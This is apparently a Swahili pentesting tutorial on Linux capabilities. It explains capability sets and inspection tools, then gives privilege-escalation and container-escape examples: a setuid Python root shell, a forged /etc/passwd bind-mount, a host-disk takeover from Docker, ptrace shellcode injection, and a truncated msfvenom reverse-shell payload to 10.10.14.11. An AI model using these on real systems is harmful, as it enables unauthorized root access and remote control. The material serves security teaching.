# <span class="translation-source-anchor" id="linux-capabilities"></span>Uwezo wa Linux

{{#include ../../banners/hacktricks-training.md}}

Uwezo wa Linux **hugawanya haki za root katika vitengo vidogo vilivyo tofauti**, na kuruhusu michakato kuwa na sehemu tu ya haki hizo. Hii hupunguza hatari kwa kuepuka kutoa haki zote za root bila sababu.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="the-problem"></span>Tatizo:

- Watumiaji wa kawaida wana ruhusa chache za kufanya shughuli kama vile kufungua soketi ghafi au kufunga bandari za Intaneti zilizo chini ya 1024; uwezo unaweza kutoa ruhusa ya kufanya shughuli inayohitajika pekee, badala ya haki zote za root.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-sets"></span>Seti za Uwezo:

Linux huweka seti hizi za uwezo kwa kila uzi, na kernel hutekeleza vizuizi vyake mchakato unapobadilisha vitambulisho vyake au kutekeleza faili.<sup>[[14]](#references)</sup>

1. **Zilizorithiwa (CapInh)**:

   - **Madhumuni**: Hutambua uwezo unaoweza kuchangia kwenye seti ya ruhusa baada ya `execve()` wakati faili inayotekelezwa ina uwezo wa faili unaorithika unaolingana.
   - **Utendaji**: Seti ya uwezo unaorithika ya uzi huhifadhiwa wakati wa `execve()`; yenyewe haiwashi uwezo huo.
   - **Vizuizi**: Kuongeza uwezo kwenye seti hii kunadhibitiwa na seti za ruhusa na mipaka.<sup>[[14]](#references)</sup>

2. **Amilifu (CapEff)**:

   - **Madhumuni**: Huonyesha uwezo halisi ambao mchakato unatumia wakati wowote.
   - **Utendaji**: Hii ndiyo seti ya uwezo ambayo kernel hukagua ili kutoa ruhusa ya shughuli mbalimbali. Kwa faili, seti hii inaweza kuwa alama inayoonyesha ikiwa uwezo unaoruhusiwa wa faili unapaswa kuchukuliwa kuwa amilifu.
   - **Umuhimu**: Seti amilifu ni muhimu kwa ukaguzi wa papo hapo wa haki, ikifanya kazi kama seti ya uwezo ambayo mchakato unaweza kutumia.

3. **Zinazoruhusiwa (CapPrm)**:

   - **Madhumuni**: Hufafanua seti ya juu kabisa ya uwezo ambao mchakato unaweza kuwa nao.
   - **Utendaji**: Mchakato unaweza kuhamisha uwezo kutoka kwenye seti ya ruhusa hadi seti yake amilifu, na hivyo kuuwezesha kutumia uwezo huo. Pia unaweza kuondoa uwezo kwenye seti yake ya ruhusa.
   - **Mpaka**: Uwezo ukiondolewa kwenye seti hii, kwa kawaida hauwezi kurejeshwa bila kutekeleza faili inayoutoa au kupitia mabadiliko mengine yenye upendeleo.<sup>[[14]](#references)</sup>

4. **Zenye mipaka (CapBnd)**:

   - **Madhumuni**: Hupunguza uwezo ambao mchakato unaweza kupata kutoka kwa faili wakati wa `execve()`, pamoja na uwezo unaoweza kuongeza kwenye seti yake ya uwezo unaorithika.
   - **Utendaji**: Seti hii hurithiwa kupitia `fork()` na kuhifadhiwa kupitia `execve()`; uwezo unaweza kuondolewa kwenye seti hii ikiwa mwitaji ana `CAP_SETPCAP`.
   - **Matumizi**: Kuondoa uwezo usiohitajika kwenye seti hii hupunguza uwezekano wa kupata haki zaidi baadaye.<sup>[[14]](#references)</sup>

5. **Za kimazingira (CapAmb)**:
   - **Madhumuni**: Huruhusu uwezo uliochaguliwa kubaki katika seti za ruhusa na amilifu wakati wa `execve()` ya programu isiyo na upendeleo.
   - **Utendaji**: Uwezo wa mazingira huongezwa kwenye seti mpya za kuruhusiwa na zinazotumika wakati faili iliyotekelezwa haina haki maalum.
   - **Vikwazo**: Uwezo unaweza kuwa wa mazingira tu ukiwemo katika seti za kuruhusiwa na za kurithishwa; kutekeleza faili ya set-user-ID/set-group-ID au faili yenye uwezo husafisha seti ya mazingira.<sup>[[8]](#references)[[9]](#references)[[14]](#references)</sup>

## <span class="translation-source-anchor" id="processes--binaries-capabilities"></span>Uwezo wa Michakato na Faili Tekelezi

### <span class="translation-source-anchor" id="processes-capabilities"></span>Uwezo wa Michakato

Ili kuona uwezo wa mchakato fulani, tumia faili ya **status** katika saraka ya /proc. Kwa kuwa hutoa maelezo zaidi, tutaweka kikomo kwa taarifa zinazohusiana na uwezo wa Linux pekee.\
Kumbuka kwamba kwa michakato yote inayoendeshwa, taarifa za uwezo huhifadhiwa kwa kila uzi, ilhali uwezo wa faili huhifadhiwa katika sifa zilizopanuliwa za `security.capability`.<sup>[[14]](#references)[[15]](#references)</sup>

Unaweza kupata uwezo uliofafanuliwa katika /usr/include/linux/capability.h

Unaweza kupata uwezo wa mchakato wa sasa kwa kutumia `cat /proc/self/status` au `capsh --print`, na wa michakato mingine katika `/proc/<pid>/status`.<sup>[[15]](#references)[[26]](#references)</sup>

```bash
cat /proc/1234/status | grep Cap
cat /proc/$$/status | grep Cap #This will print the capabilities of the current process
```

Kwa kawaida, amri hii inapaswa kurudisha mistari mitano ya uwezo kwenye mifumo mingi.<sup>[[15]](#references)</sup>

- CapInh = Uwezo uliorithiwa
- CapPrm = Uwezo unaoruhusiwa
- CapEff = Uwezo unaotumika
- CapBnd = Seti ya mipaka
- CapAmb = Seti ya uwezo wa mazingira

```bash
#These are the typical capabilities of a root owned process (all)
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000
```

Nambari hizi za heksadesimali hazieleweki. Kwa kutumia zana ya `capsh`, tunaweza kuzibadilisha kuwa majina ya uwezo.<sup>[[26]](#references)</sup>

```bash
capsh --decode=0000003fffffffff
0x0000003fffffffff=cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,37
```

Sasa tuangalie **uwezo** unaotumiwa na `ping`:

```bash
cat /proc/9491/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000000000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Ingawa hiyo inafanya kazi, kuna njia nyingine iliyo rahisi zaidi. Ili kuona uwezo wa mchakato unaoendeshwa, tumia zana ya **getpcaps** ikifuatiwa na kitambulisho cha mchakato (PID); pia inakubali orodha ya vitambulisho vya michakato.<sup>[[22]](#references)</sup>

```bash
getpcaps 1234
```

Hebu tuangalie uwezo wa `tcpdump` baada ya kuipa faili tekelezi uwezo wa `cap_net_admin` na `cap_net_raw` ili kuchunguza trafiki ya mtandao (`tcpdump` inaendeshwa katika mchakato wa 9562).<sup>[[22]](#references)[[25]](#references)</sup>

```bash
#The following command give tcpdump the needed capabilities to sniff traffic
$ setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump

$ getpcaps 9562
Capabilities for `9562': = cap_net_admin,cap_net_raw+ep

$ cat /proc/9562/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000003000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

$ capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Kama unavyoona, uwezo huo unalingana na matokeo ya njia hizo mbili za kuchunguza mchakato. Zana ya `getpcaps` hutumia libcap kuuliza uwezo wa mchakato lengwa na kuuchapisha kwa maandishi; inakubali PID moja au zaidi.<sup>[[22]](#references)</sup>

### <span class="translation-source-anchor" id="binaries-capabilities"></span>Uwezo wa Faili Tekelezi

Faili tekelezi zinaweza kuwa na uwezo wa faili unaotumika wakati wa utekelezaji. Kwa mfano, faili tekelezi ya `ping` inaweza kuwa na uwezo wa `cap_net_raw`.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/ping
/usr/bin/ping = cap_net_raw+ep
```

Unaweza **kutafuta faili tekelezi zenye uwezo** kwa kutumia `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="dropping-capabilities-with-capsh"></span>Kuondoa uwezo kwa kutumia capsh

Tukiondoa `CAP_NET_RAW` kutoka kwenye seti ya mipaka inayotumika, programu inayohitaji uwezo huo haitapaswa tena kuweza kuutumia.<sup>[[26]](#references)</sup>

```bash
capsh --drop=cap_net_raw --print -- -c "tcpdump"
```

Mbali na matokeo ya _capsh_ yenyewe, amri ya _tcpdump_ yenyewe inapaswa pia kuonyesha hitilafu.

> /bin/bash: /usr/sbin/tcpdump: Operesheni hairuhusiwi

Hitilafu inaonyesha kuwa `tcpdump` haiwezi kutekelezwa kwa uwezo wa faili ulioombwa baada ya `CAP_NET_RAW` kuondolewa kwenye seti ya mipaka.

### <span class="translation-source-anchor" id="remove-capabilities"></span>Ondoa Uwezo

Unaweza kuondoa uwezo wa faili kwa kutumia `setcap -r`.<sup>[[25]](#references)</sup>

```bash
setcap -r </path/to/binary>
```

## <span class="translation-source-anchor" id="user-capabilities"></span>Uwezo wa Mtumiaji

Linux haigawi uwezo wa faili moja kwa moja kwa mtumiaji anayeingia, lakini moduli ya PAM ya `pam_cap` inaweza kuweka uwezo unaorithika kwa vipindi vya watumiaji walioidhinishwa kwa kutumia `/etc/security/capability.conf`.<sup>[[16]](#references)</sup> Kila ingizo huunganisha majina au nambari za uwezo zilizotenganishwa kwa koma na jina moja au zaidi la watumiaji.<sup>[[17]](#references)</sup>
Mfano wa faili:

```bash
# Simple
cap_sys_ptrace               developer
cap_net_raw                  user1

# Multiple capablities
cap_net_admin,cap_net_raw    jrnetadmin
# Identical, but with numeric values
12,13                        jrnetadmin

# Combining names and numerics
cap_sys_admin,22,25          jrsysadmin
```

## <span class="translation-source-anchor" id="environment-capabilities"></span>Uwezo wa Mazingira

Kukusanya programu ifuatayo huwezesha **kufungua ganda la bash ndani ya mazingira yanayotoa uwezo**.<sup>[[14]](#references)</sup>

```c:ambient.c
/*
 * Test program for the ambient capabilities
 *
 * compile using:
 * gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
 * Set effective, inherited and permitted capabilities to the compiled binary
 * sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
 *
 * To get a shell with additional caps that can be inherited do:
 *
 * ./ambient /bin/bash
 */

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <sys/prctl.h>
#include <linux/capability.h>
#include <cap-ng.h>

static void set_ambient_cap(int cap) {
  int rc;
  capng_get_caps_process();
  rc = capng_update(CAPNG_ADD, CAPNG_INHERITABLE, cap);
  if (rc) {
    printf("Cannot add inheritable cap\n");
    exit(2);
  }
  capng_apply(CAPNG_SELECT_CAPS);
  /* Note the two 0s at the end. Kernel checks for these */
  if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, cap, 0, 0)) {
    perror("Cannot set cap");
    exit(1);
  }
}
void usage(const char * me) {
  printf("Usage: %s [-c caps] new-program new-args\n", me);
  exit(1);
}
int default_caplist[] = {
  CAP_NET_RAW,
  CAP_NET_ADMIN,
  CAP_SYS_NICE,
  -1
};
int * get_caplist(const char * arg) {
  int i = 1;
  int * list = NULL;
  char * dup = strdup(arg), * tok;
  for (tok = strtok(dup, ","); tok; tok = strtok(NULL, ",")) {
    list = realloc(list, (i + 1) * sizeof(int));
    if (!list) {
      perror("out of memory");
      exit(1);
    }
    list[i - 1] = atoi(tok);
    list[i] = -1;
    i++;
  }
  return list;
}
int main(int argc, char ** argv) {
  int rc, i, gotcaps = 0;
  int * caplist = NULL;
  int index = 1; // argv index for cmd to start
  if (argc < 2)
    usage(argv[0]);
  if (strcmp(argv[1], "-c") == 0) {
    if (argc <= 3) {
      usage(argv[0]);
    }
    caplist = get_caplist(argv[2]);
    index = 3;
  }
  if (!caplist) {
    caplist = (int * ) default_caplist;
  }
  for (i = 0; caplist[i] != -1; i++) {
    printf("adding %d to ambient list\n", caplist[i]);
    set_ambient_cap(caplist[i]);
  }
  printf("Ambient forking shell\n");
  if (execv(argv[index], argv + index))
    perror("Cannot exec");
  return 0;
}
```

```bash
gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
./ambient /bin/bash
```

Ndani ya **bash inayoendeshwa na faili ya binary iliyokusanywa yenye uwezo wa mazingira**, inawezekana kuona **uwezo mpya** (mtumiaji wa kawaida hatakuwa na uwezo wowote katika sehemu ya "sasa").<sup>[[14]](#references)</sup>

```bash
capsh --print
Current: = cap_net_admin,cap_net_raw,cap_sys_nice+eip
```

> [!CAUTION]
> Unaweza **kuongeza tu uwezo uliopo** katika seti za ruhusa na urithishaji.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-awarecapability-dumb-binaries"></span>Programu zinazotambua uwezo/Programu zisizotambua uwezo

Programu isiyotambua uwezo ni programu yenye uwezo wa faili ambayo haitumii libcap kuudhibiti. Ikiwa biti ya ufanisi ya faili imewashwa, kernel huwezesha uwezo wa faili ulioidhinishwa katika seti ya ufanisi ya mchakato; utekelezaji unaweza kushindwa ikiwa mchakato haukupata uwezo wote ulioidhinishwa.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="service-capabilities"></span>Uwezo wa Huduma

Huduma ya mfumo inayoendeshwa kama root inaweza kubaki na uwezo mpana isipokuwa mazingira yake ya utekelezaji yaweke vizuizi. Katika kitengo cha systemd, `User=` huchagua mtumiaji wa huduma na `AmbientCapabilities=` huongeza uwezo uliotajwa kwenye seti ya mazingira ya mchakato unaotekelezwa.<sup>[[18]](#references)</sup>

```bash
[Service]
User=bob
AmbientCapabilities=CAP_NET_BIND_SERVICE
```

## <span class="translation-source-anchor" id="capabilities-in-docker-containers"></span>Uwezo katika Kontena za Docker

Docker huanzisha kontena kwa seti chaguomsingi ya uwezo ambayo inaweza kubadilishwa kwa `--cap-add` na `--cap-drop`; kontena la mfano linaweza kukaguliwa kwa kutumia `amicontained`.<sup>[[19]](#references)[[24]](#references)</sup>

```bash
docker run --rm -it  r.j3ss.co/amicontained bash
Capabilities:
	BOUNDING -> chown dac_override fowner fsetid kill setgid setuid setpcap net_bind_service net_raw sys_chroot mknod audit_write setfcap

# Add a capabilities
docker run --rm -it --cap-add=SYS_ADMIN r.j3ss.co/amicontained bash

# Add all capabilities
docker run --rm -it --cap-add=ALL r.j3ss.co/amicontained bash

# Remove all and add only one
docker run --rm -it  --cap-drop=ALL --cap-add=SYS_PTRACE r.j3ss.co/amicontained bash
```

## <span class="translation-source-anchor" id="privesccontainer-escape"></span>Kuongezeka kwa Haki/Kutoroka kwenye Kontena

Uwezo ni muhimu unapotaka **kuzuia michakato yako mwenyewe baada ya kutekeleza shughuli zinazohitaji ruhusa za juu** (kwa mfano, baada ya kusanidi chroot na kuunganisha kwenye soketi). Hata hivyo, unaweza kutumiwa vibaya kwa kuipitishia amri au hoja hasidi ambazo baadaye huendeshwa kama root.<sup>[[2]](#references)</sup>

Unaweza kulazimisha programu zitumie uwezo wa faili kwa `setcap`, na kuikagua kwa `getcap`.<sup>[[23]](#references)[[25]](#references)</sup>

```bash
#Set Capability
setcap cap_net_raw+ep /sbin/ping

#Get Capability
getcap /sbin/ping
/sbin/ping = cap_net_raw+ep
```

Kwa maandishi ya uwezo wa faili, `+ep` huongeza uwezo uliotajwa kwenye seti za effective na permitted; `-` huondoa alama zilizochaguliwa.<sup>[[21]](#references)</sup>

Ili kutambua programu katika mfumo au folda zilizo na uwezo, tumia `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="exploitation-example"></span>Mfano wa unyonyaji

Katika mfano ufuatao, mfumo unagundua kuwa binary `/usr/bin/python2.6` inaweza kutumiwa vibaya kwa ajili ya kupandisha marupurupu:

```bash
setcap cap_setuid+ep /usr/bin/python2.7
/usr/bin/python2.7 = cap_setuid+ep

#Exploit
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash");'
```

**Uwezo** unaohitajika na `tcpdump` ili **kuruhusu mtumiaji yeyote kunusa pakiti**:

```bash
setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump
getcap /usr/sbin/tcpdump
/usr/sbin/tcpdump = cap_net_admin,cap_net_raw+eip
```

### <span class="translation-source-anchor" id="the-special-case-of-an-omitted-capability-name"></span>Hali maalum ya jina la uwezo lililoachwa wazi

Katika umbizo la maandishi la libcap, `getcap myelf` ikiripoti `myelf =ep` inamaanisha kuwa **uwezo wote** umewekewa alama kuwa effective na permitted, kutegemea seti ya uwezo unaoruhusiwa wa mchakato unaotekelezwa, nafasi ya mtumiaji na vizuizi vingine vya utekelezaji. Seti tupu ya uwezo wa faili ni `myelf =` (bila `e` au `p`); ni tofauti na faili isiyo na sifa ya uwezo. Faili ya `=ep` yenyewe haibadilishi UID ya mchakato kuwa root, lakini programu inayoweza kutumia `CAP_DAC_READ_SEARCH` au `CAP_DAC_OVERRIDE` inaweza kusoma faili ambazo UID yake ya Unix isingeweza kusoma vinginevyo. Thibitisha hali ya ruhusa ya faili, nafasi ya majina na uwezo effective wa programu inayotekelezwa kabla ya kuchukulia chaguo zake za ingizo kuwa njia ya kusoma faili yenye marupurupu. Tazama [umbizo la maandishi la uwezo](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html) na [tabia ya thamani tupu](https://man7.org/linux/man-pages/man8/getcap.8.html) za libcap.<sup>[[14]](#references)</sup>

## CAP_SYS_ADMIN

**[`CAP_SYS_ADMIN`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** ni uwezo wenye nguvu sana wa Linux, na mara nyingi hulinganishwa na kiwango kinachokaribia root kutokana na **marupurupu yake makubwa ya kiutawala**, kama vile kupachika vifaa au kuchezea vipengele vya kernel. Ingawa ni muhimu kwa kontena zinazoiga mifumo yote, **`CAP_SYS_ADMIN` huleta changamoto kubwa za usalama**, hasa katika mazingira ya kontena, kutokana na uwezekano wake wa kupandisha marupurupu na kuhujumu mfumo. Kwa hiyo, matumizi yake yanahitaji tathmini kali za usalama na usimamizi wa tahadhari, huku ikipendelewa sana kuondoa uwezo huu katika kontena mahususi za programu, ili kufuata **kanuni ya marupurupu ya kiwango cha chini** na kupunguza eneo la mashambulizi.<sup>[[14]](#references)</sup>

Kwa mabadiliko ya nafasi za majina, wigo ni muhimu: `setns()` hukagua `CAP_SYS_ADMIN` kwa kuzingatia nafasi ya majina ya mtumiaji inayomiliki lengwa. Kuingia kwenye nafasi ya majina ya mount pia kunahitaji `CAP_SYS_CHROOT` katika nafasi ya majina ya mtumiaji ya mpigaji. Kwa hiyo, uwezo ulio ndani ya nafasi ya majina ya mtumiaji iliyofichwa na kubadilishwa pekee hautoi ruhusa ya kuingia kiholela katika nafasi za majina za awali za seva pangishi.<sup>[[14]](#references)</sup>

**Mfano wa kutumia binary**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_admin+ep
```

Kwa kutumia Python unaweza kupachika faili ya _passwd_ iliyorekebishwa juu ya faili halisi ya _passwd_ :

```bash
cp /etc/passwd ./ #Create a copy of the passwd file
openssl passwd -1 -salt abc password #Get hash of "password"
vim ./passwd #Change roots passwords of the fake passwd file
```

Na hatimaye **pachika** faili ya `passwd` iliyorekebishwa kwenye `/etc/passwd`:

```python
from ctypes import *
libc = CDLL("libc.so.6")
libc.mount.argtypes = (c_char_p, c_char_p, c_char_p, c_ulong, c_char_p)
MS_BIND = 4096
source = b"/path/to/fake/passwd"
target = b"/etc/passwd"
filesystemtype = b"none"
options = b"rw"
mountflags = MS_BIND
libc.mount(source, target, filesystemtype, mountflags, options)
```

Kisha utaweza **`su` ukiwa root** kwa kutumia nenosiri "password".

**Mfano wa kutumia mazingira (kutoka kwenye Docker)**

Unaweza kuangalia uwezo uliowezeshwa ndani ya kontena la Docker kwa kutumia:

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Ndani ya matokeo yaliyotangulia unaweza kuona kwamba uwezo wa SYS_ADMIN umewashwa.<sup>[[14]](#references)</sup>

- **Montera**

Kwa ufikiaji unaofaa wa vifaa na namespace, hii inaweza kuruhusu kontena la Docker **kuweka diski ya mwenyeji na kufikia yaliyomo**. Nodi ya kifaa lazima iwakilishe kifaa halisi cha mwenyeji, cgroup ya kifaa lazima iruhusu kifaa hicho, na kuweka mfumo wa faili wa aina ya block kunahitaji `CAP_SYS_ADMIN` katika namespace ya awali ya mtumiaji.<sup>[[14]](#references)</sup>

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/sda1 # Replace with the validated filesystem partition or LV.
mkdir -p /mnt/host
mount -o ro "${node_root_device}" /mnt/host
cat /mnt/host/etc/hostname
umount /mnt/host
```

- **Ufikiaji kamili**

Katika mbinu iliyotangulia tuliweza kufikia diski ya mwenyeji.\
Ikiwa mwenyeji ana seva ya **ssh** , unaweza **kuunda mtumiaji ndani ya diski iliyowekwa** na kuifikia kupitia SSH.<sup>[[14]](#references)</sup>

```bash
#Like in the example before, the first step is to mount the docker host disk
node_root_device=/dev/sda1
mount "${node_root_device}" /mnt/host

#Then, search for open ports inside the docker host
nc -v -n -w2 -z 172.17.0.1 1-65535
(UNKNOWN) [172.17.0.1] 2222 (?) open

#Finally, create a new user inside the docker host and use it to access via SSH
chroot /mnt/host adduser john
ssh john@172.17.0.1 -p 2222
```

Kusoma na kuandika moja kwa moja ndani ya `/mnt/host` tayari ni ufikiaji wa mfumo wa faili wa mwenyeji. `chroot` ya mwisho ni urahisi wa kutumia njia za faili pekee na pia huhitaji `CAP_SYS_CHROOT`; si hatua inayowezesha kutoroka.

## CAP_SYS_PTRACE

Kwa `CAP_SYS_PTRACE`, mchakato unaweza kufuatilia na kukagua michakato mingine inayoonekana katika namespace yake ya PID. Ili kulenga michakato ya mwenyeji kutoka kwenye kontena la Docker, shiriki namespace ya PID ya mwenyeji kwa kutumia `--pid=host` (au jiunge na namespace iliyo na mchakato lengwa).<sup>[[14]](#references)[[20]](#references)</sup>

**[`CAP_SYS_PTRACE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** hutoa uwezo wa kutumia utendaji wa utatuzi na ufuatiliaji wa miito ya mfumo unaotolewa na `ptrace(2)` na miito ya kuambatisha kati ya maeneo ya kumbukumbu kama `process_vm_readv(2)` na `process_vm_writev(2)`. Ingawa ni muhimu kwa madhumuni ya uchunguzi na ufuatiliaji, ikiwa `CAP_SYS_PTRACE` imewashwa bila hatua za vizuizi kama kichujio cha seccomp kwenye `ptrace(2)`, inaweza kudhoofisha usalama wa mfumo kwa kiasi kikubwa. Hasa, inaweza kutumiwa kukwepa vizuizi vingine vya usalama, hasa vile vinavyowekwa na seccomp, kama inavyoonyeshwa na [uthibitisho wa dhana (PoC) kama huu](https://gist.github.com/thejh/8346f47e359adecd1d53).<sup>[[10]](#references)</sup>

**Mfano wa kutumia programu ya jozi (python)**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_ptrace+ep
```

```python
import ctypes
import sys
import struct
# Macros defined in <sys/ptrace.h>
# https://code.woboq.org/qt5/include/sys/ptrace.h.html
PTRACE_POKETEXT = 4
PTRACE_GETREGS = 12
PTRACE_SETREGS = 13
PTRACE_ATTACH = 16
PTRACE_DETACH = 17
# Structure defined in <sys/user.h>
# https://code.woboq.org/qt5/include/sys/user.h.html#user_regs_struct
class user_regs_struct(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_ulonglong),
        ("r14", ctypes.c_ulonglong),
        ("r13", ctypes.c_ulonglong),
        ("r12", ctypes.c_ulonglong),
        ("rbp", ctypes.c_ulonglong),
        ("rbx", ctypes.c_ulonglong),
        ("r11", ctypes.c_ulonglong),
        ("r10", ctypes.c_ulonglong),
        ("r9", ctypes.c_ulonglong),
        ("r8", ctypes.c_ulonglong),
        ("rax", ctypes.c_ulonglong),
        ("rcx", ctypes.c_ulonglong),
        ("rdx", ctypes.c_ulonglong),
        ("rsi", ctypes.c_ulonglong),
        ("rdi", ctypes.c_ulonglong),
        ("orig_rax", ctypes.c_ulonglong),
        ("rip", ctypes.c_ulonglong),
        ("cs", ctypes.c_ulonglong),
        ("eflags", ctypes.c_ulonglong),
        ("rsp", ctypes.c_ulonglong),
        ("ss", ctypes.c_ulonglong),
        ("fs_base", ctypes.c_ulonglong),
        ("gs_base", ctypes.c_ulonglong),
        ("ds", ctypes.c_ulonglong),
        ("es", ctypes.c_ulonglong),
        ("fs", ctypes.c_ulonglong),
        ("gs", ctypes.c_ulonglong),
    ]

libc = ctypes.CDLL("libc.so.6")

pid=int(sys.argv[1])

# Define argument type and respone type.
libc.ptrace.argtypes = [ctypes.c_uint64, ctypes.c_uint64, ctypes.c_void_p, ctypes.c_void_p]
libc.ptrace.restype = ctypes.c_uint64

# Attach to the process
libc.ptrace(PTRACE_ATTACH, pid, None, None)
registers=user_regs_struct()

# Retrieve the value stored in registers
libc.ptrace(PTRACE_GETREGS, pid, None, ctypes.byref(registers))
print("Instruction Pointer: " + hex(registers.rip))
print("Injecting Shellcode at: " + hex(registers.rip))

# Shell code copied from exploit db. https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c
shellcode = "\x48\x31\xc0\x48\x31\xd2\x48\x31\xf6\xff\xc6\x6a\x29\x58\x6a\x02\x5f\x0f\x05\x48\x97\x6a\x02\x66\xc7\x44\x24\x02\x15\xe0\x54\x5e\x52\x6a\x31\x58\x6a\x10\x5a\x0f\x05\x5e\x6a\x32\x58\x0f\x05\x6a\x2b\x58\x0f\x05\x48\x97\x6a\x03\x5e\xff\xce\xb0\x21\x0f\x05\x75\xf8\xf7\xe6\x52\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x8d\x3c\x24\xb0\x3b\x0f\x05"

# Inject the shellcode into the running process byte by byte.
for i in xrange(0,len(shellcode),4):
    # Convert the byte to little endian.
    shellcode_byte_int=int(shellcode[i:4+i].encode('hex'),16)
    shellcode_byte_little_endian=struct.pack("<I", shellcode_byte_int).rstrip('\x00').encode('hex')
    shellcode_byte=int(shellcode_byte_little_endian,16)

    # Inject the byte.
    libc.ptrace(PTRACE_POKETEXT, pid, ctypes.c_void_p(registers.rip+i),shellcode_byte)

print("Shellcode Injected!!")

# Modify the instuction pointer
registers.rip=registers.rip+2

# Set the registers
libc.ptrace(PTRACE_SETREGS, pid, None, ctypes.byref(registers))
print("Final Instruction Pointer: " + hex(registers.rip))

# Detach from the process.
libc.ptrace(PTRACE_DETACH, pid, None, None)
```

**Mfano wa kutumia programu ya jozi (gdb)**

`gdb` yenye uwezo wa `ptrace`:

```
/usr/bin/gdb = cap_sys_ptrace+ep
```

Uwezo kwenye kitatuzi ni kidokezo tu cha uchunguzi. Hakikisha kama mchakato wa sasa unaweza kutekeleza faili hiyo mahususi (pamoja na ruhusa za kundi na ACL), na kama `CAP_SYS_PTRACE` inatumika baada ya utekelezaji, na kama mchakato lengwa wenye upendeleo wa juu zaidi unaonekana na unaweza kuambatishwa katika namespace ileile ya PID. `no_new_privs`, mount ya `nosuid`, seti ya uwezo unaoweza kurithiwa, Yama, seccomp, au LSM vinaweza kubadilisha matokeo. Tazama [`capabilities(7)`](https://man7.org/linux/man-pages/man7/capabilities.7.html) na [nyaraka za Yama za kernel](https://docs.kernel.org/admin-guide/LSM/Yama.html). Orodhesha metadata ya faili na mchakato bila kuambatisha kwenye mchakato lengwa.

Unda shellcode kwa kutumia msfvenom ili kuingiza kwenye kumbukumbu kupitia gdb

```python
# msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.11 LPORT=9001 -f py -o revshell.py
buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x48\xb9\x02\x00\x23\x29\x0a\x0a\x0e\x0b"
